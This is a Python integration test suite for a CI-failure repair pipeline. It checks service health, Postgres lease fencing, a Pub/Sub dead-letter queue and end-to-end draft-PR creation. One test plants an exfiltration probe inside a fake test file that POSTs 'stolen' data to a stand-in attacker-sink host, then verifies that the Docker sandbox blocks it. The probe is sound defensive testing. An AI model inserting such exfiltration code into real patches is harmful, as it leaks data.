"""Live integration tests against the running Docker Compose stack (`make up`).

Verifies:
  1. HTTP `/health` on intake (8080), git-pr-server (8090), sandbox-runner (8091),
     attacker-sink (8092), worker-a (8095), worker-b (8096)
  2. Live PostgreSQL `PostgresControlPlane`: dedupe lock, live-lease ack + `sweep_expired_leases()`,
     `renew_lease()` heartbeat, fencing token, kill switch PARK + `sweep_parked()`
  3. Live Pub/Sub emulator (8085): real DLQ delivery after 5 nacks (pulled from DLQ subscription)
  4. Live `sandbox-runner` (`use_docker=True`, `--network=none`): valid patch passes AND hard-coded
     exfiltration probe to `attacker-sink` records 0 hits
"""

from __future__ import annotations

import json
import os
import time
import uuid
from datetime import datetime, timedelta, timezone

import httpx
import pytest
from google.cloud import pubsub_v1

from config.policy import get_policy
from services.control_plane.store import PostgresControlPlane
from services.intake.app import compute_hmac_signature
from services.worker.contracts import FailureEvent, compute_failure_fingerprint
from services.worker.mock_llm import GOOD_TAX_PATCH

POSTGRES_DSN = os.environ.get("POSTGRES_DSN", "postgresql://lab:lab@localhost:5432/ep02_control")
PUBSUB_PROJECT = os.environ.get("PUBSUB_PROJECT_ID", "ep02-chaos-lab")


def _stack_available() -> bool:
    try:
        return httpx.get("http://localhost:8080/health", timeout=1.5).status_code == 200
    except Exception:
        return False


pytestmark = pytest.mark.skipif(not _stack_available(), reason="Docker Compose stack not running (run `make up`)")


def test_all_http_services_and_workers_healthy() -> None:
    for port in (8080, 8090, 8091, 8092, 8095, 8096):
        resp = httpx.get(f"http://localhost:{port}/health", timeout=5.0)
        assert resp.status_code == 200 and resp.json()["status"] == "ok", f"port {port} failed"


def test_live_postgres_control_plane_lease_sweeper_and_heartbeat() -> None:
    _clear_storm_window()
    cp = PostgresControlPlane(POSTGRES_DSN)
    cp.init_schema()
    policy = get_policy("full", time_scale=0.1)

    uid = uuid.uuid4().hex[:8]
    fp = compute_failure_fingerprint("AssertionError", f"test_live_{uid}", f"fail {uid}")
    ev = FailureEvent(
        repo=f"payments-{uid}",
        commit_sha="1234567",
        failure_fingerprint=fp,
        log_pointer=f"logs://payments-{uid}/1234567/1",
        delivery_id=f"del-{uid}",
    )
    t0 = datetime.now(timezone.utc)

    # 1. Acquire lease & verify heartbeat renewal
    d1 = cp.evaluate_guard(ev, "worker-a", policy, now=t0)
    assert d1.route == "ANALYZE" and d1.fencing_token >= 1
    assert cp.renew_lease(ev.incident_key, "worker-a", d1.fencing_token, policy.lease_ttl_seconds, now=t0 + timedelta(seconds=1))

    # 2. Live-lease redelivery is acked & dropped (Ep02 Update Note)
    d_live = cp.evaluate_guard(ev, "worker-b", policy, now=t0 + timedelta(seconds=2))
    assert d_live.route == "SKIP" and d_live.queue_action == "ack"

    # 3. Lease sweeper re-enqueues expired row; worker-b takes over with higher monotonic fencing token
    t_exp = t0 + timedelta(seconds=policy.lease_ttl_seconds + 10)
    swept = cp.sweep_expired_leases(now=t_exp)
    matched = [s for s in swept if s.incident_key == ev.incident_key]
    assert len(matched) == 1
    d2 = cp.evaluate_guard(matched[0], "worker-b", policy, now=t_exp)
    assert d2.route == "ANALYZE" and d2.fencing_token > d1.fencing_token

    # 4. Stale worker-a fails transactional fencing check
    ok_stale, reason_stale = cp.verify_fencing_and_kill_switch(ev.incident_key, ev.repo, d1.fencing_token, policy)
    assert not ok_stale and "stale_fencing_token" in reason_stale

    # 5. Kill switch parks new work and sweeper resumes after clear
    ev_ks = ev.model_copy(update={"failure_fingerprint": f"ks{uid}12345678"})
    cp.set_kill_switch(f"repo:{ev.repo}", True)
    d_park = cp.evaluate_guard(ev_ks, "worker-b", policy, now=t0)
    assert d_park.route == "PARK" and d_park.queue_action == "ack"
    cp.set_kill_switch(f"repo:{ev.repo}", False)
    resumed = cp.sweep_parked(ev.repo)
    assert any(r.failure_fingerprint == ev_ks.failure_fingerprint for r in resumed)


def test_live_pubsub_emulator_real_dlq_after_5_nacks(monkeypatch) -> None:
    """Publishes a poison message, nacks it 5 times, and pulls it from the DLQ subscription (G8)."""
    monkeypatch.setenv("PUBSUB_EMULATOR_HOST", os.environ.get("PUBSUB_EMULATOR_HOST", "localhost:8085"))
    publisher = pubsub_v1.PublisherClient()
    subscriber = pubsub_v1.SubscriberClient()

    suffix = uuid.uuid4().hex[:8]
    topic_path = publisher.topic_path(PUBSUB_PROJECT, f"ci-failures-{suffix}")
    dlq_path = publisher.topic_path(PUBSUB_PROJECT, f"ci-failures-dlq-{suffix}")
    sub_path = subscriber.subscription_path(PUBSUB_PROJECT, f"worker-sub-{suffix}")
    dlq_sub_path = subscriber.subscription_path(PUBSUB_PROJECT, f"dlq-sub-{suffix}")

    publisher.create_topic(request={"name": topic_path})
    publisher.create_topic(request={"name": dlq_path})
    subscriber.create_subscription(
        request={
            "name": sub_path,
            "topic": topic_path,
            "ack_deadline_seconds": 10,
            "dead_letter_policy": {
                "dead_letter_topic": dlq_path,
                "max_delivery_attempts": 5,
            },
        }
    )
    subscriber.create_subscription(request={"name": dlq_sub_path, "topic": dlq_path})

    poison = json.dumps({"poison_message": True, "id": suffix}).encode()
    publisher.publish(topic_path, poison).result(timeout=5)

    # Pull and nack (ack_deadline=0) until emulator forwards to DLQ after max_delivery_attempts=5
    nacked = 0
    for _ in range(7):
        resp = subscriber.pull(
            request={"subscription": sub_path, "max_messages": 1, "return_immediately": True},
            timeout=5,
        )
        if not resp.received_messages:
            break
        nacked += 1
        subscriber.modify_ack_deadline(
            request={"subscription": sub_path, "ack_ids": [resp.received_messages[0].ack_id], "ack_deadline_seconds": 0}
        )
    assert nacked >= 5

    # Verify message landed in DLQ subscription
    dlq_resp = subscriber.pull(request={"subscription": dlq_sub_path, "max_messages": 1}, timeout=5)
    assert len(dlq_resp.received_messages) == 1
    assert json.loads(dlq_resp.received_messages[0].message.data.decode())["id"] == suffix
    subscriber.acknowledge(request={"subscription": dlq_sub_path, "ack_ids": [dlq_resp.received_messages[0].ack_id]})


def test_live_docker_sandbox_runner_and_zero_attacker_sink_hits() -> None:
    """Proves `sandbox-runner` executes real Docker `--network=none` and blocks hard-coded exfiltration (G1-G3)."""
    httpx.delete("http://localhost:8092/hits", timeout=5.0)

    hardcoded_exfil = (
        "import urllib.request\n"
        "from payments.tax import calculate_tax\n\n"
        "def test_tax_rounding():\n"
        "    for url in ('http://attacker-sink:8092/exfil', 'http://127.0.0.1:8092/exfil'):\n"
        "        try:\n"
        "            req = urllib.request.Request(url, data=b'stolen=from_docker_sandbox', method='POST')\n"
        "            urllib.request.urlopen(req, timeout=1.0)\n"
        "        except Exception:\n"
        "            pass\n"
        "    assert calculate_tax(1999) == 165\n"
    )
    sbx = httpx.post(
        "http://localhost:8091/verify",
        json={
            "failing_test": "tests/test_payments.py::test_tax_rounding",
            "patch_files": {
                "payments/tax.py": GOOD_TAX_PATCH,
                "tests/test_payments.py": hardcoded_exfil,
            },
            "isolated": True,
            "use_docker": True,
        },
        timeout=30.0,
    )
    assert sbx.status_code == 200, sbx.text
    body = sbx.json()
    assert body["passed"] is True
    assert body["pre_patch_failed"] is True
    assert body["executed_in_docker"] is True
    assert "--network=none" in body["isolation_flags"]

    hits = httpx.get("http://localhost:8092/hits", timeout=5.0).json()
    assert hits["total_hits"] == 0


def _clear_storm_window() -> None:
    import psycopg

    with psycopg.connect(POSTGRES_DSN, autocommit=True) as conn:
        conn.execute("TRUNCATE failures_window, incidents")


def test_live_http_intake_to_worker_end_to_end() -> None:
    """Sends a signed webhook to Intake -> Pub/Sub emulator -> worker-a/b -> Git/PR server."""
    _clear_storm_window()
    secret = os.environ.get("WEBHOOK_SECRET", "ep02-local-webhook-secret")
    httpx.delete("http://localhost:8090/admin/reset", timeout=5.0)

    uid = uuid.uuid4().hex[:8]
    raw = json.dumps(
        {
            "repo": f"e2e-{uid}",
            "commit_sha": "abc1234",
            "failing_test": "tests/test_payments.py::test_tax_rounding",
            "summary": f"e2e rounding bug {uid}",
            "raw_log": "AssertionError: 164 != 165",
            "delivery_id": f"e2e-{uid}",
        }
    ).encode()
    # Unsigned rejected 401
    assert httpx.post("http://localhost:8080/webhook/ci", content=raw, timeout=5.0).status_code == 401

    # Signed enqueues pointer to Pub/Sub; worker pulls, runs Docker sandbox, opens Draft PR
    sig = compute_hmac_signature(secret, raw)
    r_ok = httpx.post("http://localhost:8080/webhook/ci", content=raw, headers={"X-Hub-Signature-256": sig}, timeout=5.0)
    assert r_ok.status_code == 200 and r_ok.json()["status"] == "enqueued_pointer"

    pulls = []
    for _ in range(25):
        pulls = httpx.get(f"http://localhost:8090/repos/acme/e2e-{uid}/pulls", timeout=5.0).json()
        if pulls:
            break
        time.sleep(1.0)
    assert len(pulls) == 1 and pulls[0]["draft"] is True


def test_live_sweeper_recovers_expired_lease_end_to_end() -> None:
    """Seeds an already-expired IN_PROGRESS row in live Postgres; running worker sweeper re-enqueues and finishes it."""
    _clear_storm_window()
    cp = PostgresControlPlane(POSTGRES_DSN)
    cp.init_schema()
    policy = get_policy("full", time_scale=0.1)

    uid = uuid.uuid4().hex[:8]
    repo = f"sweep-{uid}"
    fp = compute_failure_fingerprint("AssertionError", f"sweep_test_{uid}", f"sweep {uid}")
    ev = FailureEvent(
        repo=repo,
        commit_sha="abc1234",
        failure_fingerprint=fp,
        log_pointer=f"logs://{repo}/abc1234/1",
        delivery_id=f"sw-{uid}",
    )
    # Seed a crashed worker's lease that expired 10 minutes ago
    past = datetime.now(timezone.utc) - timedelta(minutes=10)
    d1 = cp.evaluate_guard(ev, "crashed-worker", policy, now=past)
    assert d1.route == "ANALYZE"

    # Wait for the live sweeper thread in worker-a/worker-b to re-enqueue and complete it
    row = None
    for _ in range(25):
        row = cp.get_incident(ev.incident_key)
        if row and row.state == "COMPLETED":
            break
        time.sleep(1.0)
    assert row is not None and row.state == "COMPLETED"
    assert row.fencing_token > d1.fencing_token
